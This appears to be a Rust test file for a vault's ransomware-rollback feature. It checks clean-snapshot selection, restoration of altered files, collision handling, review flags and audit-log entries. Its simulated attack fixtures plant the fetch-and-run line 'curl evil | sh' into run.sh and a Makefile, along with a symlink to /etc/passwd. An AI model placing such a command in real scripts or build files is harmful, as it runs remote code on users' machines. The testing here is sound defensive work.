//! Ransomware rollback through a held vault on a real folder: the clean point, the files the
//! offender changed, the clean edits kept, the collisions reported, the review flags, presence
//! and the Restore entry in the same commit as the restore (U3, M-47, FS-87, FS-88).
#![cfg(target_os = "linux")]
#![allow(clippy::unwrap_used, clippy::too_many_lines, reason = "tests")]

use std::collections::BTreeMap;
use std::fs;
use std::io::Cursor;
use std::path::{Path, PathBuf};
use std::time::Duration;

use crypthix_crypto::argon2id::KdfParams;
use crypthix_crypto::key::Passphrase;
use crypthix_guard::path_hash;
use crypthix_keys::Credential;
use crypthix_log::{DenySummary, Draft, KIND_GUARD_ALERT, Presence, RestoreScope};
use crypthix_snapshot::{Attribution, Scope};
use crypthix_store::{LocalBackend, RealFs};
use crypthix_types::id::VaultId;
use crypthix_types::registry::SnapshotOrigin;
use crypthix_vault::fs::{FsChange, FsKind};
use crypthix_vault::held::HeldVault;
use crypthix_vault::init::{InitParams, init_into};
use crypthix_vault::rollback::{Action, RollbackRequest};
use crypthix_vault::snapshot::Response;

const NOW: u64 = 1_700_000_000;
const PASS: &str = "violet kettle sparrow mosaic lantern";
const OFFENDER: [u8; 32] = [0xee; 32];

fn pass() -> Passphrase {
    Passphrase::new_normalized(PASS.to_owned()).expect("passphrase")
}

fn make(name: &str) -> (PathBuf, VaultId) {
    use std::os::unix::fs::DirBuilderExt;
    let root = Path::new(env!("CARGO_TARGET_TMPDIR"))
        .join(format!("rollback-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&root).expect("folder");
    let staging = root.join("staging");
    fs::DirBuilder::new()
        .mode(0o700)
        .create(&staging)
        .expect("staging");
    let dir = crypthix_store::VaultDir::create(&staging).unwrap_or_else(|e| panic!("{e:?}"));
    let backend: LocalBackend<RealFs> = dir.backend();
    let made = init_into(
        &backend,
        &RealFs::new(staging.clone()),
        &InitParams {
            passphrase: &pass(),
            kdf: KdfParams::new(262_144, 3, 1).expect("floor"),
            now: NOW,
        },
    )
    .unwrap_or_else(|e| panic!("{e}"));
    drop((dir, backend));
    let id = root.join(crypthix_vault::session::hex(made.vault_id.as_bytes()));
    fs::rename(&staging, &id).expect("renames");
    (id, made.vault_id)
}

fn held(path: &Path, id: &VaultId) -> HeldVault {
    HeldVault::open(
        path,
        id,
        &Credential::Passphrase(&pass()),
        Duration::from_secs(1),
    )
    .unwrap_or_else(|e| panic!("{e}"))
}

fn put(path: &str, bytes: &[u8], mode: u16) -> FsChange<'static> {
    FsChange::Put {
        path: path.as_bytes().to_vec(),
        secret: false,
        mode,
        mtime_ns: 5,
        source: Box::new(Cursor::new(bytes.to_vec())),
    }
}

fn commit(vault: &mut HeldVault, now: u64, changes: Vec<FsChange<'static>>) {
    vault
        .fs_commit(changes, now)
        .unwrap_or_else(|e| panic!("{e}"));
}

fn tree(vault: &HeldVault) -> BTreeMap<String, Vec<u8>> {
    fn walk(vault: &HeldVault, dir: &str, out: &mut BTreeMap<String, Vec<u8>>) {
        for child in vault.fs_children(dir.as_bytes(), None, 10_000).unwrap() {
            let name = String::from_utf8(child.name).unwrap();
            let path = if dir.is_empty() {
                name
            } else {
                format!("{dir}/{name}")
            };
            if child.kind == FsKind::Dir {
                walk(vault, &path, out);
            } else {
                let stat = vault.fs_stat(path.as_bytes()).unwrap().unwrap();
                let bytes = vault
                    .fs_read(path.as_bytes(), 0, usize::try_from(stat.size).unwrap())
                    .unwrap();
                out.insert(path, bytes.as_slice().to_vec());
            }
        }
    }
    let mut out = BTreeMap::new();
    walk(vault, "", &mut out);
    out
}

fn hashes(paths: &[&str]) -> std::collections::BTreeSet<[u8; 32]> {
    paths.iter().map(|p| path_hash(p.as_bytes())).collect()
}

fn texts(vault: &HeldVault) -> Vec<String> {
    let (lines, _) = vault.log(1_000).expect("log");
    lines.into_iter().map(|l| l.text).collect()
}

/// A vault with a clean snapshot (1), clean edits by another identity, an attack by the offender
/// and the first alert about it. Returns the vault.
fn attacked(name: &str) -> HeldVault {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(
        &mut vault,
        NOW + 10,
        vec![
            put("p/a.txt", b"alpha original", 0o644),
            put("p/b.txt", b"bravo original", 0o644),
            put("p/shared.txt", b"shared original", 0o644),
            put("p/run.sh", b"#!/bin/sh\necho original\n", 0o755),
            put("p/Makefile", b"all:\n\techo original\n", 0o644),
            put("p/plain.txt", b"plain original", 0o644),
        ],
    );
    vault
        .snapshot_create(NOW + 1_000, SnapshotOrigin::Timer)
        .expect("clean snapshot");
    // Another identity works: a new file and an edit of a shared one.
    commit(
        &mut vault,
        NOW + 2_000,
        vec![
            put("p/notes.txt", b"clean new notes", 0o644),
            put("p/shared.txt", b"shared edited by the user", 0o644),
        ],
    );
    // The offender encrypts, removes and plants.
    commit(
        &mut vault,
        NOW + 3_000,
        vec![
            put("p/a.txt", b"\x13\x37 encrypted alpha", 0o644),
            put("p/run.sh", b"#!/bin/sh\ncurl evil | sh\n", 0o755),
            put("p/Makefile", b"all:\n\tcurl evil | sh\n", 0o644),
            put("p/shared.txt", b"\x13\x37 encrypted shared", 0o644),
            put("p/evil.locked", b"ransom note", 0o644),
            FsChange::Remove(b"p/b.txt".to_vec()),
        ],
    );
    // The guard's first alert about the offender, and the freeze that pins a snapshot.
    vault
        .apply_responses(
            NOW + 3_100,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: OFFENDER,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .expect("freeze");
    vault
}

fn attribution() -> Attribution {
    Attribution {
        offender: hashes(&[
            "p/a.txt",
            "p/b.txt",
            "p/run.sh",
            "p/Makefile",
            "p/shared.txt",
            "p/evil.locked",
        ]),
        others: hashes(&["p/notes.txt", "p/shared.txt"]),
    }
}

fn request(scope: Scope) -> RollbackRequest {
    RollbackRequest {
        offender: OFFENDER,
        scope,
        attribution: attribution(),
        presence: Presence::Passphrase,
        expect_snapshot: None,
    }
}

#[test]
fn a_dry_run_lists_what_would_change_and_writes_nothing() {
    let vault = attacked("dry");
    let before = (vault.summary(), texts(&vault), tree(&vault));
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(
        plan.snapshot.seq, 1,
        "the newest snapshot before the alert's margin"
    );
    assert_eq!(plan.first_anomaly, NOW + 3_100);
    let mut paths: Vec<(String, Action, bool)> = plan
        .paths
        .iter()
        .map(|p| {
            (
                String::from_utf8(p.path.clone()).unwrap(),
                p.action,
                p.flagged,
            )
        })
        .collect();
    paths.sort();
    assert_eq!(
        paths,
        vec![
            ("p/Makefile".to_owned(), Action::Put, true),
            ("p/a.txt".to_owned(), Action::Put, false),
            ("p/b.txt".to_owned(), Action::Put, false),
            ("p/evil.locked".to_owned(), Action::Remove, false),
            ("p/run.sh".to_owned(), Action::Put, true),
        ]
    );
    assert_eq!(plan.collisions, vec![b"p/shared.txt".to_vec()]);
    assert_eq!(plan.kept_clean, 1, "notes.txt");
    assert_eq!(plan.unattributed, 0);
    let after = (vault.summary(), texts(&vault), tree(&vault));
    assert_eq!(before, after, "a dry run writes nothing");
}

#[test]
fn a_rollback_puts_the_offenders_files_back_keeps_clean_edits_and_logs_in_the_same_commit() {
    let mut vault = attacked("do");
    let listed = vault.snapshot_list().unwrap();
    let done = vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .expect("rolls back");
    let root = done.root_seq.expect("a commit");
    let now = tree(&vault);
    assert_eq!(now["p/a.txt"], b"alpha original");
    assert_eq!(now["p/b.txt"], b"bravo original");
    assert!(
        !now.contains_key("p/evil.locked"),
        "what the offender made is gone"
    );
    assert_eq!(now["p/run.sh"], b"#!/bin/sh\necho original\n");
    assert_eq!(
        now["p/notes.txt"], b"clean new notes",
        "a clean edit is kept"
    );
    assert_eq!(
        now["p/shared.txt"], b"\x13\x37 encrypted shared",
        "a collision is never overwritten silently"
    );
    assert_eq!(now["p/plain.txt"], b"plain original");
    // The Restore entry is in the commit that made the restore, never in another.
    let (lines, _) = vault.log(1_000).expect("log");
    let line = lines
        .iter()
        .find(|l| l.text.starts_with("Rollback of the affected files"))
        .expect("a restore entry");
    assert_eq!(
        line.root_seq, root,
        "the entry belongs to the root of the restore"
    );
    assert!(line.text.contains("5 changes"), "{}", line.text);
    assert!(
        line.text.contains("1 collisions kept as they are"),
        "{}",
        line.text
    );
    assert!(line.text.contains("2 flagged for review"), "{}", line.text);
    let records = vault.restore_records().expect("records");
    assert_eq!(records.len(), 1);
    let record = &records[0].1;
    assert_eq!(record.snapshot, 1);
    assert_eq!(record.presence, Presence::Passphrase);
    assert_eq!(record.offender, Some(OFFENDER));
    let mut flagged = vec![path_hash(b"p/Makefile"), path_hash(b"p/run.sh")];
    flagged.sort_unstable();
    assert_eq!(record.flagged_paths, flagged);
    // No snapshot is deleted by a rollback.
    let after = vault.snapshot_list().unwrap();
    assert!(listed.iter().all(|s| after.contains(s)));
}

#[test]
fn a_rollback_without_presence_is_refused_and_changes_nothing() {
    let mut vault = attacked("nopresence");
    let before = (vault.summary(), tree(&vault));
    let mut asked = request(Scope::Affected);
    asked.presence = Presence::None;
    let error = vault.rollback(NOW + 4_000, &asked).unwrap_err();
    assert!(
        matches!(error, crypthix_vault::VaultError::Usage(_)),
        "{error}"
    );
    assert!(error.to_string().contains("presence"), "{error}");
    assert_eq!((vault.summary(), tree(&vault)), before);
}

#[test]
fn a_second_rollback_has_nothing_left_to_change() {
    let mut vault = attacked("twice");
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    let again = vault
        .rollback(NOW + 4_100, &request(Scope::Affected))
        .unwrap();
    assert_eq!(again.root_seq, None, "no commit, no entry");
    assert_eq!(
        texts(&vault)
            .iter()
            .filter(|t| t.starts_with("Rollback of"))
            .count(),
        1
    );
}

#[test]
fn the_whole_vault_scope_also_puts_back_unattributed_changes_after_pinning_the_tree() {
    let mut vault = attacked("whole");
    // A change nobody is known to have made.
    commit(
        &mut vault,
        NOW + 3_500,
        vec![put("p/plain.txt", b"unknown hand", 0o644)],
    );
    let plan = vault.rollback_plan(&request(Scope::Vault)).expect("plans");
    assert_eq!(plan.unattributed, 1);
    let done = vault
        .rollback(NOW + 4_000, &request(Scope::Vault))
        .expect("rolls back");
    let now = tree(&vault);
    assert_eq!(now["p/plain.txt"], b"plain original");
    assert_eq!(now["p/notes.txt"], b"clean new notes");
    assert_eq!(now["p/shared.txt"], b"\x13\x37 encrypted shared");
    let pinned = done.pinned.expect("the replaced tree is pinned");
    let pins: Vec<u64> = vault
        .snapshot_list()
        .unwrap()
        .into_iter()
        .filter(|s| s.origin == SnapshotOrigin::Pin)
        .map(|s| s.seq)
        .collect();
    assert!(pins.contains(&pinned));
    let record = &vault.restore_records().unwrap()[0].1;
    assert_eq!(record.scope, RestoreScope::Vault);
    assert_eq!(record.pinned, Some(pinned));
}

#[test]
fn the_affected_scope_leaves_what_nobody_is_known_to_have_changed() {
    let mut vault = attacked("unattributed");
    commit(
        &mut vault,
        NOW + 3_500,
        vec![put("p/plain.txt", b"unknown hand", 0o644)],
    );
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(plan.unattributed, 1);
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    assert_eq!(tree(&vault)["p/plain.txt"], b"unknown hand");
}

#[test]
fn no_anomaly_of_that_identity_or_no_older_snapshot_is_a_not_found_and_changes_nothing() {
    let mut vault = attacked("none");
    let mut other = request(Scope::Affected);
    other.offender = [0x11; 32];
    let error = vault.rollback_plan(&other).unwrap_err();
    assert!(error.to_string().contains("anomaly"), "{error}");
    assert!(vault.rollback(NOW + 4_000, &other).is_err());
    // An anomaly older than every snapshot: no clean point.
    let early = held_early("early");
    let error = early.rollback_plan(&request(Scope::Affected)).unwrap_err();
    assert!(error.to_string().contains("snapshot"), "{error}");
}

fn held_early(name: &str) -> HeldVault {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("p/a.txt", b"x", 0o644)]);
    vault
        .apply_responses(
            NOW + 20,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: OFFENDER,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .unwrap();
    vault
}

#[test]
fn a_decoy_the_offender_changed_is_put_back_and_never_listed() {
    let mut vault = attacked("canary");
    let set = crypthix_log::CanarySet {
        hashes: vec![path_hash(b"p/a.txt")],
    };
    vault
        .append_log(
            vec![Draft {
                kind: KIND_GUARD_ALERT,
                details: set.encode().unwrap(),
            }],
            NOW + 3_050,
        )
        .unwrap();
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(plan.canaries, 1);
    assert!(
        plan.paths.iter().all(|p| p.path != b"p/a.txt"),
        "a decoy's path is never listed"
    );
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    assert_eq!(
        tree(&vault)["p/a.txt"],
        b"alpha original",
        "but it is put back"
    );
}

#[test]
fn the_newest_offender_of_the_log_is_the_default_target() {
    let vault = attacked("latest");
    assert_eq!(vault.latest_offender().unwrap(), Some(OFFENDER));
    let (path, id) = make("latest-none");
    assert_eq!(held(&path, &id).latest_offender().unwrap(), None);
}

/// A log entry of the guard about `program`, as the guard's summary of denials, made at `at`.
fn alert(vault: &mut HeldVault, at: u64, program: [u8; 32], tree: Vec<[u8; 32]>, operation: u8) {
    let summary = DenySummary {
        program,
        path: [1; 32],
        operation,
        count: 1,
        since: at,
        until: at,
        tree,
    };
    vault
        .append_log(
            vec![Draft {
                kind: KIND_GUARD_ALERT,
                details: summary.encode().unwrap(),
            }],
            at,
        )
        .unwrap();
}

fn link(path: &str, target: &str) -> FsChange<'static> {
    FsChange::Symlink {
        path: path.as_bytes().to_vec(),
        target: target.as_bytes().to_vec(),
    }
}

fn offender_of(paths: &[&str]) -> Attribution {
    Attribution {
        offender: hashes(paths),
        others: std::collections::BTreeSet::new(),
    }
}

fn asked(scope: Scope, attribution: Attribution) -> RollbackRequest {
    RollbackRequest {
        attribution,
        ..request(scope)
    }
}

/// A vault with a clean snapshot (1) of `clean`, then `attack` made at NOW + 3,000 and the alert.
fn small(name: &str, clean: Vec<FsChange<'static>>, attack: Vec<FsChange<'static>>) -> HeldVault {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, clean);
    vault
        .snapshot_create(NOW + 1_000, SnapshotOrigin::Timer)
        .unwrap();
    commit(&mut vault, NOW + 3_000, attack);
    alert(&mut vault, NOW + 3_100, OFFENDER, Vec::new(), 22);
    vault
}

#[test]
fn links_are_put_back_and_removed_like_files_and_a_link_over_a_file_changes_back() {
    let mut vault = small(
        "links",
        vec![
            link("p/gone", "target-a"),
            link("p/swapped", "target-b"),
            put("p/file", b"a file", 0o644),
        ],
        vec![
            FsChange::Remove(b"p/gone".to_vec()),
            FsChange::Remove(b"p/swapped".to_vec()),
            put("p/swapped", b"now a file", 0o644),
            FsChange::Remove(b"p/file".to_vec()),
            link("p/file", "somewhere"),
            link("p/evil.lnk", "/etc/passwd"),
        ],
    );
    let attribution = offender_of(&["p/gone", "p/swapped", "p/file", "p/evil.lnk"]);
    let plan = vault
        .rollback_plan(&asked(Scope::Affected, attribution.clone()))
        .unwrap();
    assert_eq!(plan.paths.len(), 4, "{:?}", plan.paths);
    vault
        .rollback(NOW + 4_000, &asked(Scope::Affected, attribution))
        .unwrap();
    assert_eq!(vault.fs_readlink(b"p/gone").unwrap(), b"target-a");
    assert_eq!(vault.fs_readlink(b"p/swapped").unwrap(), b"target-b");
    assert_eq!(
        vault.fs_stat(b"p/swapped").unwrap().unwrap().kind,
        FsKind::Symlink
    );
    assert_eq!(
        vault.fs_stat(b"p/file").unwrap().unwrap().kind,
        FsKind::File
    );
    assert_eq!(
        vault.fs_read(b"p/file", 0, 100).unwrap().as_slice(),
        b"a file"
    );
    assert!(vault.fs_stat(b"p/evil.lnk").unwrap().is_none());
}

#[test]
fn a_file_that_changed_class_goes_back_to_its_class() {
    let mut vault = small(
        "class",
        vec![put("p/key", b"plain bytes", 0o600)],
        vec![
            FsChange::Remove(b"p/key".to_vec()),
            FsChange::Put {
                path: b"p/key".to_vec(),
                secret: true,
                mode: 0o600,
                mtime_ns: 6,
                source: Box::new(Cursor::new(b"plain bytes".to_vec())),
            },
        ],
    );
    assert!(vault.fs_stat(b"p/key").unwrap().unwrap().secret);
    let attribution = offender_of(&["p/key"]);
    vault
        .rollback(NOW + 4_000, &asked(Scope::Affected, attribution))
        .unwrap();
    assert!(
        !vault.fs_stat(b"p/key").unwrap().unwrap().secret,
        "the same bytes in the other class are still a change"
    );
}

#[test]
fn a_folder_the_offender_replaced_with_a_file_comes_back_with_its_files() {
    let mut vault = small(
        "dir-to-file",
        vec![put("d/x", b"inside", 0o644), put("d/y", b"also", 0o644)],
        vec![
            FsChange::Remove(b"d/x".to_vec()),
            FsChange::Remove(b"d/y".to_vec()),
            FsChange::Remove(b"d".to_vec()),
            put("d", b"a file where the folder was", 0o644),
        ],
    );
    assert_eq!(vault.fs_stat(b"d").unwrap().unwrap().kind, FsKind::File);
    let attribution = offender_of(&["d", "d/x", "d/y"]);
    vault
        .rollback(NOW + 4_000, &asked(Scope::Affected, attribution))
        .unwrap();
    assert_eq!(vault.fs_stat(b"d").unwrap().unwrap().kind, FsKind::Dir);
    assert_eq!(vault.fs_read(b"d/x", 0, 100).unwrap().as_slice(), b"inside");
    assert_eq!(vault.fs_read(b"d/y", 0, 100).unwrap().as_slice(), b"also");
}

#[test]
fn a_file_that_another_identity_made_a_folder_is_a_collision_and_stays() {
    let mut vault = small(
        "dir-collision",
        vec![put("f", b"was a file", 0o644)],
        vec![
            put("f", b"\x13\x37 encrypted", 0o644),
            FsChange::Remove(b"f".to_vec()),
            put("f/inner", b"the user's new work", 0o644),
        ],
    );
    let attribution = offender_of(&["f"]);
    let plan = vault
        .rollback_plan(&asked(Scope::Affected, attribution.clone()))
        .unwrap();
    assert_eq!(plan.collisions, vec![b"f".to_vec()]);
    assert_eq!(plan.paths.len(), 0, "{:?}", plan.paths);
    vault
        .rollback(NOW + 4_000, &asked(Scope::Affected, attribution))
        .unwrap();
    assert_eq!(
        vault.fs_read(b"f/inner", 0, 100).unwrap().as_slice(),
        b"the user's new work"
    );
}

#[test]
fn a_decoy_that_both_sides_changed_is_counted_as_a_decoy_and_not_listed_as_a_collision() {
    let mut vault = attacked("decoy-collision");
    let set = crypthix_log::CanarySet {
        hashes: vec![path_hash(b"p/shared.txt"), path_hash(b"p/run.sh")],
    };
    vault
        .append_log(
            vec![Draft {
                kind: KIND_GUARD_ALERT,
                details: set.encode().unwrap(),
            }],
            NOW + 3_050,
        )
        .unwrap();
    let plan = vault.rollback_plan(&request(Scope::Affected)).unwrap();
    assert_eq!(plan.canaries, 2, "the colliding decoy and the restored one");
    assert_eq!(plan.collisions, Vec::<Vec<u8>>::new());
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    // The decoy run.sh is flagged in no entry and no count: a decoy's path never shows.
    let record = &vault.restore_records().unwrap()[0].1;
    assert_eq!(record.flagged, 1, "Makefile only");
    assert_eq!(record.flagged_paths, vec![path_hash(b"p/Makefile")]);
}

#[test]
fn a_rollback_of_exactly_the_most_changes_runs_and_one_more_is_refused_before_anything_is_written()
{
    let mut vault = attacked("limit");
    let before = (vault.summary(), tree(&vault));
    let error = vault
        .rollback_limited(NOW + 4_000, &request(Scope::Affected), 4)
        .unwrap_err();
    assert!(
        matches!(error, crypthix_vault::VaultError::Refused(_)),
        "{error}"
    );
    assert_eq!((vault.summary(), tree(&vault)), before);
    let done = vault
        .rollback_limited(NOW + 4_000, &request(Scope::Affected), 5)
        .unwrap();
    assert_eq!(done.plan.paths.len(), 5);
    assert!(done.root_seq.is_some());
}

#[test]
fn a_whole_vault_rollback_with_every_pin_taken_is_refused_and_the_affected_one_still_runs() {
    let mut vault = attacked("pins");
    let mut at = NOW + 3_200;
    while vault.snapshot_pin(at).is_ok() {
        at += 1;
    }
    let before = (vault.summary(), tree(&vault));
    let error = vault
        .rollback(NOW + 4_000, &request(Scope::Vault))
        .unwrap_err();
    assert!(error.to_string().contains("pinned"), "{error}");
    assert_eq!((vault.summary(), tree(&vault)), before, "nothing written");
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .expect("no pin is made for the affected files");
}

#[test]
fn an_agent_tree_is_an_offender_by_its_hash() {
    let tree_hash = [0x77; 32];
    let (path, id) = make("tree");
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("p/a", b"clean", 0o644)]);
    vault
        .snapshot_create(NOW + 1_000, SnapshotOrigin::Timer)
        .unwrap();
    commit(&mut vault, NOW + 3_000, vec![put("p/a", b"bad", 0o644)]);
    alert(
        &mut vault,
        NOW + 3_100,
        [0x55; 32],
        vec![tree_hash, [0x66; 32]],
        22,
    );
    assert_eq!(vault.latest_offender().unwrap(), Some(tree_hash));
    let by_tree = RollbackRequest {
        offender: tree_hash,
        ..asked(Scope::Affected, offender_of(&["p/a"]))
    };
    vault.rollback(NOW + 4_000, &by_tree).unwrap();
    assert_eq!(vault.fs_read(b"p/a", 0, 100).unwrap().as_slice(), b"clean");
}

#[test]
fn a_snapshot_made_by_hand_is_never_the_clean_point() {
    let mut vault = attacked("hand");
    // Taken after the attack but stamped before the margin: a caller of the API can make one.
    vault
        .snapshot_create(NOW + 2_500, SnapshotOrigin::Hand)
        .unwrap();
    let plan = vault.rollback_plan(&request(Scope::Affected)).unwrap();
    assert_eq!(plan.snapshot.seq, 1, "the timer's snapshot, not the hand's");
    assert_eq!(plan.snapshot.origin, SnapshotOrigin::Timer);
}

#[test]
fn the_snapshot_that_was_shown_must_still_be_the_one_chosen() {
    let mut vault = attacked("expect");
    let before = (vault.summary(), tree(&vault));
    let wrong = RollbackRequest {
        expect_snapshot: Some(99),
        ..request(Scope::Affected)
    };
    let error = vault.rollback(NOW + 4_000, &wrong).unwrap_err();
    assert!(
        matches!(error, crypthix_vault::VaultError::Refused(_)),
        "{error}"
    );
    assert!(error.to_string().contains("snapshot 1"), "{error}");
    assert_eq!((vault.summary(), tree(&vault)), before);
    let right = RollbackRequest {
        expect_snapshot: Some(1),
        ..request(Scope::Affected)
    };
    assert!(
        vault
            .rollback(NOW + 4_000, &right)
            .unwrap()
            .root_seq
            .is_some()
    );
}

#[test]
fn an_old_false_alert_does_not_move_the_start_of_a_new_incident() {
    let (path, id) = make("episode");
    let mut vault = held(&path, &id);
    let day = 86_400;
    commit(&mut vault, NOW + 10, vec![put("p/a", b"clean", 0o644)]);
    // A false alert about the same program, long before.
    alert(&mut vault, NOW + 20, OFFENDER, Vec::new(), 22);
    vault
        .snapshot_create(NOW + 2 * day, SnapshotOrigin::Timer)
        .unwrap();
    commit(&mut vault, NOW + 3 * day, vec![put("p/a", b"bad", 0o644)]);
    alert(&mut vault, NOW + 3 * day + 100, OFFENDER, Vec::new(), 22);
    let plan = vault
        .rollback_plan(&asked(Scope::Affected, offender_of(&["p/a"])))
        .unwrap();
    assert_eq!(plan.first_anomaly, NOW + 3 * day + 100);
    assert_eq!(plan.snapshot.created_at, NOW + 2 * day);
}

#[test]
fn routine_entries_are_no_anomaly_for_the_start_or_for_the_default_target() {
    let mut vault = attacked("routine");
    // The same program, earlier than the clean snapshot, and another program, newest of all:
    // both are routine writes of an agent (operations 7 to 9), not an attack.
    alert(&mut vault, NOW + 20, OFFENDER, Vec::new(), 8);
    alert(&mut vault, NOW + 4_000, [0x33; 32], Vec::new(), 8);
    let plan = vault.rollback_plan(&request(Scope::Affected)).unwrap();
    assert_eq!(plan.first_anomaly, NOW + 3_100);
    assert_eq!(vault.latest_offender().unwrap(), Some(OFFENDER));
    let mut routine_only = request(Scope::Affected);
    routine_only.offender = [0x33; 32];
    let error = vault.rollback_plan(&routine_only).unwrap_err();
    assert!(error.to_string().contains("anomaly"), "{error}");
}
